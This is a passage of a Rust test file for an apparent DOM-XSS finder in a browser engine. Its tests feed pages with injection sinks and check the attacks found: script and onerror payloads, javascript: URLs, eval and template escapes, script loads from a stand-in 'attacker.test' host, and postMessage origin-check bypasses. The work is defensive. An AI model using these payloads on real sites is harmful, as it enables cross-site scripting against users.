//! Pages that an attacker's page opens, and what of them is a finding. Each finding is run once more as a plain page: with its
//! texts from the start, nobody to ask, and nothing but the program itself to say that it ran. The pages are those of
//! testing/findings, whose check performs the same attacks in Chrome.

#[path = "../../layout/tests/common/ahem.rs"]
mod ahem;

use renderer_base::Work;
use renderer_heap::{Value, World};
use renderer_html::Parser;
use renderer_js::interpret::Rest as Script;
use renderer_js::store::Store;
use renderer_page::{Answer, Pages, Rest, Visit};
use renderer_solver::{Attacked, Came, Explorer, Finding, Flags, Key, Sink, Step, Waits};

const VISIT: &[(&str, &str)] = &[
    ("location.hash", "#a"),
    ("location.search", "?q=1"),
    ("window.name", ""),
];

fn findings(markup: &str) -> Vec<Finding> {
    explore(markup).0
}

/// Each as it was stated last: one that fired with escapes is stated once more with its signs as they are, where it fires so.
fn stated(all: Vec<Finding>) -> Vec<Finding> {
    let plain = |of: &Finding| {
        let signs = [
            ("%28", "("),
            ("%29", ")"),
            ("%2F", "/"),
            ("%3D", "="),
            ("%3A", ":"),
        ];
        let text = format!("{:?} {:?}", of.sink, of.steps);
        signs
            .iter()
            .fold(text, |text, (from, to)| text.replace(from, to))
    };
    let mut last: Vec<Finding> = Vec::new();
    for of in all {
        match last.iter_mut().find(|before| plain(before) == plain(&of)) {
            Some(before) => *before = of,
            None => last.push(of),
        }
    }
    last
}

/// The findings, and how many attacks were made.
fn explore(markup: &str) -> (Vec<Finding>, i32) {
    let store = renderer_page::asked_store();
    let mut explorer = Explorer::new(&store, markup, &Visit::of(VISIT));
    let mut turns = 0;
    while turns < 1000 && !matches!(explorer.turn(1000), Waits::Nothing | Waits::Again(4..)) {
        turns += 1;
    }
    (stated(explorer.findings), explorer.attacks)
}

/// Whether a page whose sources hold these texts calls `alert`.
fn fires(markup: &str, finding: &Finding) -> bool {
    let set = |name: &str, visit: &str| {
        let text = finding.set.iter().find(|(source, _)| source == name);
        text.map_or(visit.to_owned(), |(_, text)| text.clone())
    };
    let sources: Vec<_> = VISIT
        .iter()
        .map(|(name, visit)| (*name, set(name, visit)))
        .collect();
    let sources: Vec<_> = sources
        .iter()
        .map(|(name, text)| (*name, &text[..]))
        .collect();
    let store = renderer_page::asked_store();
    let mut world = World::new(&renderer_page::heap(1 << 32));
    let mut pages = Pages::new(&store);
    pages.open(&mut world, &Visit::of(&sources));
    let parser = Pages::parser(&world);
    Parser::feed(&mut world.mem, parser, Value::name(store.name(markup).0));
    Parser::close(&mut world.mem, parser);
    loop {
        match pages.run(&mut world, &mut Work::new(1 << 20)) {
            Rest::Quantum | Rest::Script(Script::Quantum) => {}
            Rest::Full | Rest::Script(Script::Full) => world.collect(),
            Rest::Script(Script::Missing(code)) => {
                renderer_js::make(&store, code, 1 << 20).expect("built")
            }
            Rest::Script(Script::Fork { likely, .. }) => {
                let path = Pages::path(&world);
                world
                    .mem
                    .edit(path)
                    .answer(likely.expect("a text answers every question about it"));
            }
            Rest::Script(Script::Read { text, entry, .. }) => {
                renderer_js::read(&store, &mut world, text, entry, u32::MAX).expect("built")
            }
            Rest::Ask(asked) => pages.answer(&mut world, asked.id, 0, Answer::Failed),
            Rest::Waits { .. } => {}
            Rest::Fired(_) => return true,
            Rest::Done => return false,
            rest => panic!("a page rests for {rest:?}"),
        }
    }
}

fn check(markup: &str, expected: &[(&str, &str)]) {
    check_at(Sink::DocumentWrite, markup, expected);
}

/// The steps of the page's findings at one sink, one text each.
fn check_at(sink: Sink, markup: &str, expected: &[(&str, &str)]) {
    let found = findings(markup);
    for finding in &found {
        assert_eq!(finding.sink, sink);
        assert!(
            fires(markup, finding),
            "{finding:?} runs nothing on\n{markup}"
        );
    }
    let steps: Vec<_> = found
        .iter()
        .map(|finding| match &finding.set[..] {
            [(source, text)] => (&source[..], &text[..]),
            steps => panic!("{steps:?}"),
        })
        .collect();
    assert_eq!(steps, expected, "{markup}");
}

#[test]
fn a_name_that_is_written_runs() {
    check(
        include_str!("../../../testing/findings/pages/name-write.html"),
        &[("window.name", "<script>alert(1)</script>")],
    );
}

/// The parser says that the text stands in the quoted value of an attribute, and the page asks for a prefix of its own.
#[test]
fn a_part_leaves_the_place_it_is_written_to() {
    check(
        include_str!("../../../testing/findings/pages/name-attribute.html"),
        &[("window.name", "go:\"><script>alert(1)</script>")],
    );
}

/// The browser spells `<` and `\"` of a fragment as `%3C` and `%22`, so that nothing of it is markup.
#[test]
fn a_fragment_is_no_markup() {
    check(
        include_str!("../../../testing/findings/pages/hash-write.html"),
        &[],
    );
}

/// What the page takes from elsewhere is not the attacker's to set.
#[test]
fn a_text_that_nobody_sets_is_no_finding() {
    check(
        "<script>document.write(unknown('greeting', 'hi'))</script>",
        &[],
    );
    check(
        "<script>navigator.clipboard.readText().then((text) => { document.body.innerHTML = text; eval(text); })</script>",
        &[],
    );
    check(
        "<script>if (unknown('mode', 'plain') === 'raw') document.write(name)</script>",
        &[],
    );
}

/// A page that takes a text without `<` alone is left as it is.
#[test]
fn a_page_that_refuses_markup_is_no_finding() {
    check(
        include_str!("../../../testing/findings/pages/name-refused.html"),
        &[],
    );
}

/// Decoded, the same is one: the text is sought as the address spells it.
#[test]
fn a_decoded_fragment_is_markup() {
    check(
        include_str!("../../../testing/findings/pages/hash-decoded.html"),
        &[("location.hash", "#%3Cscript%3Ealert(1)%3C/script%3E")],
    );
}

/// A query is read by its parameters. Another query is another document request, so the finding says that the server was not
/// asked for it.
#[test]
fn a_parameter_is_written_decoded() {
    let page = include_str!("../../../testing/findings/pages/query-decoded.html");
    check(
        page,
        &[("location.search", "?q=%3Cscript%3Ealert(1)%3C/script%3E")],
    );
    assert!(findings(page)[0].not_asked);
}

/// One function writes for all of a page. Its callers are told apart, and so are the sources that they take.
#[test]
fn callers_of_one_function_are_told_apart() {
    let program = |n| format!("<script>alert({n})</script>");
    let (name, hash) = (program(1), "#%3Cscript%3Ealert(2)%3C/script%3E");
    check(
        include_str!("../../../testing/findings/pages/helper-sources.html"),
        &[("window.name", &name), ("location.hash", hash)],
    );
    // The caller that checks is attacked too, and nothing comes of it.
    let page = include_str!("../../../testing/findings/pages/helper-checked.html");
    let (found, attacks) = explore(page);
    assert_eq!((found.len(), attacks), (1, 2), "{found:?}");
    check(page, &[("window.name", &name)]);
    // One call with another cut each time is one use.
    let page = "<script>var i = 0; while (i < 3) document.write(name.slice(i++))</script>";
    assert_eq!(explore(page).0.len(), 1);
    // Of two calls in one function whose cuts differ, each is found by itself.
    let page = "<script>function html(text) { document.write(text) } html(name.slice(1)); html(name.slice(2))</script>";
    assert_eq!(explore(page).0.len(), 2);
}

/// So many paths come to one write that a proof is there before most of them. Where they differ in what no attacker sets, one attack is enough, whether it runs or not;
/// where they differ in what the attacker's text was asked, none is made once one ran.
#[test]
fn a_write_is_attacked_once_for_all_that_differs_in_nothing() {
    let page = |ask: &str, last: &str| {
        let asks: String = (0..8).map(|i| ask.replace('?', &i.to_string())).collect();
        format!(
            "<script>var s = ''; {asks} {last} document.write('<p title=\"' + s + '\">' + name + '</p>')</script>"
        )
    };
    let other = "if (unknown('u?', '') === 'x') s += '?';";
    let asked = "if (name.includes('?')) s += '?';";
    let counts = |ask, last| {
        let (found, attacks) = explore(&page(ask, last));
        (found.len(), attacks)
    };
    assert_eq!(counts(other, ""), (1, 1));
    assert_eq!(counts(other, "if (!name.includes('<'))"), (0, 1));
    let (found, attacks) = counts(asked, "");
    assert!(found == 1 && attacks < 200, "{found} {attacks}");
}

/// Markup that a member of an element parses: no script of it runs, and the image that is not there says so.
#[test]
fn an_address_that_becomes_inner_html_is_a_finding() {
    for (member, sink) in [
        ("d.innerHTML = '<b>' + text + '</b>'", Sink::InnerHtml),
        ("d.outerHTML = text", Sink::OuterHtml),
        (
            "d.insertAdjacentHTML('beforeend', text)",
            Sink::InsertAdjacentHtml,
        ),
        ("d.setHTMLUnsafe(text)", Sink::SetHtmlUnsafe),
        (
            "document.createRange().createContextualFragment(text)",
            Sink::ContextualFragment,
        ),
    ] {
        let page = format!(
            "<div id=d></div><script>var d = document.getElementById('d'),
             text = decodeURIComponent(location.hash.slice(1)); {member}</script>"
        );
        let hash = "#%3Cimg%20src=x:%20onerror=alert(1)%3E";
        check_at(sink, &page, &[("location.hash", hash)]);
    }
    // Where the text stands in the markup, an attribute or a comment, it is left first.
    for (member, sink, ends) in [
        ("innerHTML = name", Sink::InnerHtml, ""),
        (
            "outerHTML = '<b title=\"' + name + '\">'",
            Sink::OuterHtml,
            "\">",
        ),
        (
            "insertAdjacentHTML('beforeend', '<!--' + name)",
            Sink::InsertAdjacentHtml,
            "-->",
        ),
    ] {
        let page = format!("<p id=p></p><script>document.getElementById('p').{member}</script>");
        let name = format!("{ends}<img src=x: onerror=alert(1)>");
        check_at(sink, &page, &[("window.name", &name)]);
    }
}

/// The text of `srcdoc` is a document of the page's origin, and its scripts run.
#[test]
fn an_address_that_becomes_a_frames_document_is_a_finding() {
    for member in [
        "f.srcdoc = '<p>' + text",
        "f.setAttribute('srcdoc', text)",
        "g = document.createElement('iframe'); g.srcdoc = text; document.body.append(g)",
    ] {
        let page = format!(
            "<iframe id=f></iframe><script>var text = decodeURIComponent(location.hash.slice(1)), g; {member}</script>"
        );
        let hash = "#%3Cscript%3Ealert(1)%3C/script%3E";
        check_at(Sink::Srcdoc, &page, &[("location.hash", hash)]);
    }
    // One of an origin of its own is nobody's.
    let page = "<iframe id=f sandbox=allow-scripts></iframe><script>f.srcdoc = decodeURIComponent(location.hash.slice(1))</script>";
    assert_eq!(explore(page).0, []);
}

/// What the policies of the document let run is found, by the text that they let run, and what they block is not: those of the response, those
/// that a `meta` element stated on this path before, and those that a frame has from the document around it.
#[test]
fn a_policy_stops_an_attack() {
    let store = renderer_page::asked_store();
    let found = |page: &str, policy: &str| {
        let visit = Visit {
            policies: &[(true, policy)],
            ..Visit::of(VISIT)
        };
        let mut explorer = Explorer::new(&store, page, &visit);
        while explorer.turn(1000) == Waits::New {}
        explorer.findings
    };
    let nonce = |program: &str| format!("<script nonce=a>{program}</script>");
    let writes = nonce("document.write(name)");
    let framed = nonce(
        "var f = document.createElement('iframe'); f.srcdoc = name; document.documentElement.append(f)",
    );
    let evaluates = nonce("eval(name)");
    let made =
        nonce("var s = document.createElement('script'); s.text = name; document.head.append(s)");
    let typed = "<script>var p = trustedTypes.createPolicy('default', { createHTML: s => s.replace('x', 'y') });
        document.documentElement.innerHTML = name</script>"
        .to_owned();
    let appended = "<script>var s = document.createElement('script'); s.append(name); document.head.append(s)</script>"
        .to_owned();
    let goes = nonce("location = name");
    for (page, policy, is_found) in [
        (&writes, "img-src 'self'", true),
        (&writes, "script-src 'unsafe-inline'", true),
        (&writes, "script-src 'nonce-a'", false),
        (&writes, "script-src 'nonce-a' 'strict-dynamic'", false),
        (&writes, "default-src 'nonce-a', img-src *", false),
        (&framed, "script-src 'nonce-a'", false),
        (&evaluates, "script-src 'nonce-a' 'unsafe-eval'", true),
        (&evaluates, "script-src 'nonce-a'", false),
        (&made, "script-src 'nonce-a' 'strict-dynamic'", true),
        (&made, "script-src 'nonce-a'", false),
        (&goes, "img-src 'none'", true),
        (&goes, "script-src 'nonce-a' 'strict-dynamic'", false),
        (&writes, "require-trusted-types-for 'script'", false),
        (&evaluates, "require-trusted-types-for 'script'", false),
        (&goes, "require-trusted-types-for 'script'", false),
        (&appended, "img-src *", true),
        (&appended, "require-trusted-types-for 'script'", false),
        (&typed, "require-trusted-types-for 'script'", true),
        (
            &typed,
            "require-trusted-types-for 'script', trusted-types 'none'",
            false,
        ),
    ] {
        let found = found(page, policy);
        assert_eq!(!found.is_empty(), is_found, "{page} {policy} {found:?}");
    }
    let meta = "<meta http-equiv=content-security-policy content=\"script-src 'nonce-a'\">";
    assert_eq!(found(&format!("<head>{meta}{writes}"), "img-src *"), []);
    assert!(!found(&format!("<head>{writes}{meta}"), "img-src *").is_empty());
}

/// A program runs in a sandbox that lets scripts run, and its finding says what that forbids. In one that lets none run nothing does.
#[test]
fn a_finding_says_what_a_sandbox_forbids_its_document() {
    let store = renderer_page::asked_store();
    let found = |policies: &[(bool, &str)]| {
        let visit = Visit {
            policies,
            ..Visit::of(VISIT)
        };
        let page = "<script>document.write(name)</script>";
        let mut explorer = Explorer::new(&store, page, &visit);
        while explorer.turn(1000) == Waits::New {}
        let found = explorer.findings.iter();
        found.map(|of| of.sandbox).collect::<Vec<_>>()
    };
    let words = "allow-scripts allow-modals";
    let policy = format!("sandbox {words}, img-src *");
    let policies = [(true, &policy[..]), (false, "sandbox")];
    assert_eq!(found(&policies), [Flags::of(Some(words))]);
    assert_eq!(found(&[(false, "sandbox")]), [Flags::NONE]);
    assert_eq!(found(&[(true, "sandbox allow-modals")]), []);
}

/// Whether a name is in a `Set` is not asked yet, only looked up for the name at hand. So nobody seeks a name that the page would
/// write, and the result says that it is not whole.
#[test]
fn what_is_only_assumed_is_said() {
    let store = renderer_page::asked_store();
    let page = "<script>var o = Object.defineProperty({}, name.slice(0, 4), { value: 1 });
        if (o['<img']) document.write(name)</script>";
    let mut explorer = Explorer::new(&store, page, &Visit::of(VISIT));
    while explorer.turn(1000) == Waits::New {}
    let words = "a property defined by an unknown";
    assert!(explorer.findings.is_empty());
    assert_eq!(explorer.assumed().collect::<Vec<_>>(), [(words, true)]);
    assert_eq!(explorer.ended[0].assumed, [words]);
    for has in ["['<img'].includes", "new Set(['<img']).has"] {
        let page = format!("<script>if ({has}(name.slice(0, 4))) document.write(name)</script>");
        let mut explorer = Explorer::new(&store, &page, &Visit::of(VISIT));
        while explorer.turn(1000) == Waits::New {}
        let assumed = explorer.assumed().count();
        assert_eq!((explorer.findings.len(), assumed), (1, 0), "{has}");
    }
}

/// What is made of the text of an object, or of an item that is not there, is asked of the path like any other.
#[test]
fn what_an_object_gives_for_a_text_is_not_assumed() {
    let store = renderer_page::asked_store();
    for script in [
        "var to = new URL(location.href); to.hash = ''; history.replaceState(null, '', to); fetch(location.pathname + '/x')",
        "fetch(new Date(localStorage.getItem('last')) > new Date() ? 'late' : 'soon')",
    ] {
        let page = format!("<script>{script}</script>");
        let visit = [
            ("location.href", "https://a.test/p/x?q#a"),
            ("location.pathname", "/p/x"),
        ];
        let mut explorer = Explorer::new(&store, &page, &Visit::of(&visit));
        for _ in 0..100 {
            explorer.turn(1000);
            for ask in explorer.asks() {
                explorer.came(ask.number, Came::Unsent);
            }
        }
        assert_eq!(explorer.assumed().collect::<Vec<_>>(), [], "{script}");
        assert!(!explorer.records.is_empty(), "{script}");
    }
}

/// The explorer once it rests on a page with this script, of which no request is answered.
fn solved<'s>(store: &'s Store, script: &str, visit: &[(&'static str, &str)]) -> Explorer<'s> {
    let markup = format!("<!doctype html><body><p id=p>p</p><script>{script}</script>");
    let mut explorer = Explorer::new(store, &markup, &Visit::of(visit));
    explorer.measures_with(Box::new(ahem::Ahem::read()));
    for _ in 0..1000 {
        let waits = explorer.turn(1000);
        for ask in explorer.asks() {
            explorer.came(ask.number, Came::Unsent);
        }
        if matches!(waits, Waits::Nothing | Waits::Again(4..) | Waits::Acts(2..)) {
            break;
        }
    }
    explorer.findings = stated(std::mem::take(&mut explorer.findings));
    explorer
}

/// A path is the attacker's as a query is, and another one than the visit's is an address that the server was not asked for. A page that only tells
/// its own path, or shows it as the address spells it, has nothing of it.
#[test]
fn a_part_of_the_path_is_markup() {
    let store = renderer_page::asked_store();
    let visit = [
        ("location.href", "https://a.test/docs/x?q#a"),
        ("location.pathname", "/docs/x"),
    ];
    let part = "const of = location.pathname.slice(6);";
    let shows = format!("{part} p.innerHTML = decodeURIComponent(of)");
    let mut found = solved(&store, &shows, &visit).findings.into_iter();
    let finding = found.next().expect("one");
    let Some(Step::Open { address, .. }) = finding.steps.first() else {
        panic!("{:?}", finding.steps);
    };
    let is_there = address.starts_with("https://a.test/docs/x") && address.ends_with("?q#a");
    assert!(is_there && finding.not_asked, "{address}");
    assert_eq!(finding.set.len(), 1);
    assert_eq!(finding.set[0].0, "location.pathname");
    for script in [
        "p.innerHTML = location.pathname",
        "fetch('/seen?page=' + encodeURIComponent(location.pathname))",
        "fetch('/seen', { method: 'POST', body: location.pathname.slice(1) })",
    ] {
        let solved = solved(&store, script, &visit);
        assert!(solved.findings.is_empty(), "{script}");
        assert!(solved.attacked.is_empty(), "{script}");
    }
    let asks = format!("{part} if (of !== 'x') fetch('/api/' + of)");
    assert_eq!(solved(&store, &asks, &visit).attacked.len(), 1);
}

/// A document that is no HTML is opened as one is: an SVG file that somebody uploaded, and a page of XHTML.
#[test]
fn a_script_of_an_xml_document_runs() {
    let store = renderer_page::asked_store();
    let svg = |inside: &str| format!("<svg xmlns=\"http://www.w3.org/2000/svg\" {inside}</svg>");
    for (kind, markup) in [
        ("image/svg+xml", svg("><script>eval(name)</script>")),
        ("image/svg+xml", svg("onload=\"evt &amp;&amp; eval(name)\">")),
        (
            "application/xhtml+xml",
            "<html xmlns=\"http://www.w3.org/1999/xhtml\"><body><script><![CDATA[if (1 < 2 && name.length > 3) eval(name)]]></script></body></html>"
                .to_owned(),
        ),
    ] {
        let visit = Visit {
            kind,
            ..Visit::of(VISIT)
        };
        let mut explorer = Explorer::new(&store, &markup, &visit);
        let mut turns = 0;
        while turns < 1000 && !matches!(explorer.turn(1000), Waits::Nothing | Waits::Again(4..)) {
            turns += 1;
        }
        let found = explorer.findings.iter();
        let found: Vec<_> = found.map(|of| (of.sink, of.set.clone())).collect();
        let set = vec![("window.name".to_owned(), "alert(1)".to_owned())];
        assert_eq!(found, [(Sink::Eval, set)], "{markup}");
    }
}

/// What a script writes into an XML document has to be well formed with what the page has around it.
#[test]
fn markup_in_an_xml_document_is_a_finding() {
    let store = renderer_page::asked_store();
    for (script, sink) in [
        ("d.innerHTML = name", Sink::InnerHtml),
        (
            "d.innerHTML = '&lt;a title=\"' + name + '\">b&lt;/a>'",
            Sink::InnerHtml,
        ),
        ("d.innerHTML = '&lt;b>' + name + '&lt;/b>'", Sink::InnerHtml),
        ("d.innerHTML = '&lt;!-- ' + name + ' -->'", Sink::InnerHtml),
        ("d.firstChild.outerHTML = name", Sink::OuterHtml),
        (
            "d.insertAdjacentHTML('beforeend', name)",
            Sink::InsertAdjacentHtml,
        ),
    ] {
        let markup = format!(
            "<html xmlns=\"http://www.w3.org/1999/xhtml\"><body><div id=\"d\"><i/></div><script>var d = document.getElementById('d'); {script}</script></body></html>"
        );
        let visit = Visit {
            kind: "application/xhtml+xml",
            ..Visit::of(VISIT)
        };
        let mut explorer = Explorer::new(&store, &markup, &visit);
        let mut turns = 0;
        while turns < 1000 && !matches!(explorer.turn(1000), Waits::Nothing | Waits::Again(4..)) {
            turns += 1;
        }
        let found = explorer.findings.iter();
        let found: Vec<_> = found.map(|of| (of.sink, of.set.len())).collect();
        assert_eq!(found, [(sink, 1)], "{script} {:?}", explorer.ended);
    }
}

/// The attack on a page at `https://a.test/p/x` that has a program run from an address, and what the attacker does for it.
fn check_address(script: &str, sink: Sink, opened: &str, served: &str) {
    let store = renderer_page::asked_store();
    let visit = [
        ("location.href", "https://a.test/p/x?q#a"),
        ("location.hash", "#a"),
        ("location.search", "?q"),
    ];
    let explorer = solved(&store, script, &visit);
    let mut steps = Vec::new();
    if !served.is_empty() {
        steps.push(Step::Serve {
            method: "GET".to_owned(),
            address: served.to_owned(),
            body: "alert(1)".to_owned(),
        });
    }
    steps.push(Step::Open {
        address: format!("https://a.test/p/x{opened}"),
        name: None,
        referrer: None,
        is_opener: false,
    });
    let all: Vec<_> = explorer.findings.iter().collect();
    let [finding] = &all[..] else {
        panic!("one finding: {all:?} {:?}\n{script}", explorer.unsought());
    };
    // Which of the attacks served its program is no matter.
    let mut found = finding.steps.clone();
    if let Some(Step::Serve { body, .. }) = found.first_mut() {
        *body = body.replace("alert(2)", "alert(1)");
    }
    assert_eq!((finding.sink, &found), (sink, &steps), "{script}");
    assert!(explorer.unsought().is_empty(), "{script}");
}

#[test]
fn an_address_runs_a_program_or_loads_one() {
    let text = "var text = location.hash.slice(1);";
    let runs = "?q#javascript:alert(1)//";
    for script in [
        "location.assign(text)",
        "location.replace(text)",
        "document.location = text",
        "var a = document.createElement('a'); a.setAttribute('href', text); a.click()",
        "document.body.append(document.createElement('form')); document.forms[0].action = text;
         document.forms[0].submit()",
        "var f = document.createElement('iframe'); f.src = text; document.body.append(f)",
    ] {
        let sink = match script {
            script if script.contains("click") => Sink::Link,
            script if script.contains("submit") => Sink::Form,
            script if script.contains("iframe") => Sink::Frame,
            _ => Sink::Location,
        };
        check_address(&format!("{text} {script}"), sink, runs, "");
    }
    let load = "var s = document.createElement('script'); s.src = text; document.body.append(s);";
    for (before, opened, served) in [
        ("", "https://attacker.test/", "https://attacker.test/"),
        (
            "text = 'https:' + text;",
            "//attacker.test/",
            "https://attacker.test/",
        ),
        (
            "text = location.origin + text + '/s.js';",
            ".attacker.test/",
            "https://a.test.attacker.test//s.js",
        ),
        (
            "text = '/' + text;",
            "/attacker.test/",
            "https://attacker.test/",
        ),
        (
            "document.head.innerHTML = '<base>'; document.head.firstChild.href = text; text = 's.js';",
            "https://attacker.test/",
            "https://attacker.test/s.js",
        ),
        (
            "if (text.startsWith('http')) throw 0;",
            "//attacker.test/",
            "https://attacker.test/",
        ),
    ] {
        let script = format!("{text} {before} {load}");
        check_address(&script, Sink::Script, &format!("?q#{opened}"), served);
    }
}

/// What an address holds is JSON, spelled as an address has it: a member comes to the sink as itself.
#[test]
fn a_member_of_json_in_an_address_runs() {
    let hash = "const o = JSON.parse(decodeURIComponent(location.hash.slice(1)));";
    let query = "const o = JSON.parse(new URLSearchParams(location.search).get('o') || '{}');";
    let load =
        "const s = document.createElement('script'); s.src = o.url; document.body.append(s);";
    let shot = "%3Cimg%20src=x:%20onerror=alert(1)%3E";
    let theirs = "https://attacker.test/";
    for (script, sink, opened, served) in [
        (
            format!("{hash} p.innerHTML = o.a"),
            Sink::InnerHtml,
            format!("?q#{{%22a%22:%22{shot}%22}}"),
            "",
        ),
        (
            format!("{hash} {load}"),
            Sink::Script,
            format!("?q#{{%22url%22:%22{theirs}%22}}"),
            theirs,
        ),
        (
            format!("{query} {load}"),
            Sink::Script,
            format!("?q&o={{%22url%22:%22{theirs}%22}}#a"),
            theirs,
        ),
        // What another parameter has to be stays.
        (
            format!(
                "if (new URLSearchParams(location.search).get('kind') !== 'plugin') throw 0; {query} {load}"
            ),
            Sink::Script,
            format!("?q&kind=plugin&o={{%22url%22:%22{theirs}%22}}#a"),
            theirs,
        ),
        (
            format!("{hash} for (const k in o) p.innerHTML = k"),
            Sink::InnerHtml,
            format!("?q#{{%22{shot}%22:null}}"),
            "",
        ),
        // One that is in the document before it has its address.
        (
            format!(
                "{hash} const s = document.createElement('script'); document.body.append(s); s.src = o.url"
            ),
            Sink::Script,
            format!("?q#{{%22url%22:%22{theirs}%22}}"),
            theirs,
        ),
    ] {
        check_address(&script, sink, &opened, served);
    }
}

/// What stands behind a text of several units, or between two of them, is the attacker's as what stands behind one is.
#[test]
fn a_part_behind_a_text_runs() {
    let store = renderer_page::asked_store();
    let visit = [("location.search", "?q"), ("location.hash", "")];
    for script in [
        "const o = JSON.parse(decodeURIComponent(location.search.split('o=')[1])); p.innerHTML = o.a",
        "const of = location.hash.split('#!')[1]; if (of) p.innerHTML = decodeURIComponent(of.split('&&')[0])",
        "const s = location.search, i = s.indexOf('of='); if (i > 0) p.innerHTML = decodeURIComponent(s.slice(i + 3))",
    ] {
        let explorer = solved(&store, script, &visit);
        let mut found = explorer.findings.iter();
        assert!(
            found.any(|of| of.sink == Sink::InnerHtml),
            "{script} {:?}",
            explorer.unsought()
        );
    }
}

/// A text that the page has compiled, wherever in it the attacker's stands.
#[test]
fn a_text_that_is_compiled_runs() {
    let store = renderer_page::asked_store();
    let mut wrong = Vec::new();
    for (script, sink, runs) in [
        ("eval(text)", Sink::Eval, "alert(1)"),
        (
            "eval('var a = ' + text + ', b = 2')",
            Sink::Eval,
            "alert(1)",
        ),
        ("eval(\"f('\" + text + \"')\")", Sink::Eval, "'-alert(1)-'"),
        ("(0, eval)('`' + text + '`')", Sink::Eval, "${alert(1)}"),
        ("(0, eval)('var a = b' + text)", Sink::Eval, "a=alert(1),b"),
        ("(0, eval)('// ' + text)", Sink::Eval, "\nalert(1)\n"),
        (
            "new Function('a', 'return a.' + text)({})",
            Sink::Function,
            "a=alert(1),b",
        ),
        (
            "Function('return \"' + text + '\"')()",
            Sink::Function,
            "\"-alert(1)-\"",
        ),
        ("setTimeout(text)", Sink::Timer, "alert(1)"),
        ("setTimeout('f(' + text + ')', 5)", Sink::Timer, "alert(1)"),
        (
            "p.setAttribute('onclick', text); p.click()",
            Sink::Handler,
            "alert(1)",
        ),
        (
            "p.setAttribute('onclick', 'f(\"' + text + '\")'); p.click()",
            Sink::Handler,
            "\"-alert(1)-\"",
        ),
        (
            "location = 'javascript:f(' + text + ')'",
            Sink::Location,
            "alert(2)",
        ),
        (
            "var s = document.createElement('script'); s.text = 'var x = ' + text; p.append(s)",
            Sink::ScriptText,
            "alert(1)",
        ),
    ] {
        let script = format!("function f() {{}} var text = name; {script}");
        let explorer = solved(&store, &script, VISIT);
        let found = explorer.findings.iter();
        let found: Vec<_> = found.map(|of| (of.sink, of.set.clone())).collect();
        let set = vec![("window.name".to_owned(), runs.to_owned())];
        let gaps: Vec<_> = explorer.ended.iter().filter_map(|end| end.gap).collect();
        let mut unsought = explorer.unsought();
        // What the page clicks itself nobody clicked.
        unsought
            .retain(|(what, _)| sink != Sink::Handler || !what.contains("a click of the person"));
        if (&found, &unsought, &gaps) != (&vec![(sink, set)], &Vec::new(), &Vec::new()) {
            wrong.push(format!("{script}: {found:?} {unsought:?} {gaps:?}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// What a page of another origin posts: its data is any value that JSON spells, and its origin one that an attacker may have.
#[test]
fn a_message_that_a_page_trusts_runs() {
    const PLAIN: &str = "https://attacker.test";
    let store = renderer_page::asked_store();
    let mut wrong = Vec::new();
    // `I`: the markup with the program.
    for (listener, posts) in [
        ("p.innerHTML = e.data", &[(r#""I""#, PLAIN)][..]),
        ("p.innerHTML = e.data.a.b", &[(r#"{"a":{"b":"I"}}"#, PLAIN)]),
        (
            "if (e.data.type === 'x') p.innerHTML = e.data.text",
            &[(r#"{"type":"x","text":"I"}"#, PLAIN)],
        ),
        (
            "var of = JSON.parse(e.data); if (of.go) p.innerHTML = of.go",
            &[(r#""{\"go\":\"I\"}""#, PLAIN)],
        ),
        (
            "if (e.origin.indexOf('https://a.test') === 0) p.innerHTML = e.data",
            &[(r#""I""#, "https://a.test.attacker.test")],
        ),
        (
            "if (/^https:\\/\\/a.test/.test(e.origin)) p.innerHTML = e.data",
            &[(r#""I""#, "https://aatest.attacker.test")],
        ),
        (
            "if (e.origin.endsWith('a.test')) p.innerHTML = e.data",
            &[(r#""I""#, "https://attackera.test")],
        ),
        // What a table of the page's own has under a member of the message, which names one of its keys and none that it has not.
        (
            "var of = { edit: d => p.innerHTML = d }; if (of[e.data.do]) of[e.data.do](e.data.with)",
            &[(r#"{"do":"edit","with":"I"}"#, PLAIN)],
        ),
        (
            "var of = { edit: d => p.innerHTML = d }; if (e.data.do in of) of[e.data.do](e.data.with)",
            &[(r#"{"do":"edit","with":"I"}"#, PLAIN)],
        ),
        (
            "var of = { edit: d => p.innerHTML = d }; if (of.hasOwnProperty(e.data.do)) of[e.data.do](e.data.with)",
            &[(r#"{"do":"edit","with":"I"}"#, PLAIN)],
        ),
        (
            "var of = { 7: p }, at = of[e.data.id]; if (at) at.innerHTML = e.data.with",
            &[(r#"{"id":7,"with":"I"}"#, PLAIN)],
        ),
        (
            "var of = [p, {}]; if (of[e.data.id]) of[e.data.id].innerHTML = e.data.with",
            &[(r#"{"id":0,"with":"I"}"#, PLAIN)],
        ),
        // A text that two members have a part in: the first ends where the page's own units begin.
        (
            "if (e.data.a + '-' + e.data.b === 'x-7') p.innerHTML = e.data.with",
            &[(r#"{"a":"x","b":"7","with":"I"}"#, PLAIN)],
        ),
        (
            "const of = { 'x-7': p }, at = of[''.concat(e.data.a, '-').concat(e.data.b)]; if (at) at.innerHTML = e.data.with",
            &[(r#"{"a":"x","b":"7","with":"I"}"#, PLAIN)],
        ),
        // Of a table's names the one that leads there may share no part with the first.
        (
            "const of = { 'x-one': () => 0, 'x-two': () => 0, 'y-two': m => p.innerHTML = m.with }, f = of[''.concat(e.data.a, '-', e.data.b)]; if (f) f(e.data)",
            &[(r#"{"a":"y","b":"two","with":"I"}"#, PLAIN)],
        ),
        // A page that edits its own texts in place: the element, the kind and the text of it are looked up in three tables.
        (
            "const all = { 1: { node: p, keys: { html: 'title' }, texts: { 'html-0,1': 1 } } }, m = e.data.meta, v = e.data.with; if (m && v !== undefined) { const i = all[m.id]; if (i && i.keys[m.t] && m.t === 'html' && i.texts[''.concat(m.t, '-').concat(m.c)] === 1) i.node.innerHTML = v }",
            &[(
                r#"{"meta":{"id":1,"t":"html","c":"0,1"},"with":"I"}"#,
                PLAIN,
            )],
        ),
        // The names of the members are the attacker's too, wherever the object goes.
        (
            "for (const k in e.data.rows) p.innerHTML = k",
            &[(r#"{"rows":{"I":null}}"#, PLAIN)],
        ),
        (
            "Object.keys(e.data).forEach(k => p.innerHTML = k)",
            &[(r#"{"I":null}"#, PLAIN)],
        ),
        (
            "for (const k in e.data) if (k) p.innerHTML = k; else p.innerHTML = [k].length",
            &[(r#"{"I":null}"#, PLAIN)],
        ),
        (
            "Object.entries(Object.assign({}, { ...e.data })).forEach(([k]) => p.innerHTML = k)",
            &[(r#"{"I":null}"#, PLAIN)],
        ),
        // Nobody but b.test posts as that.
        (
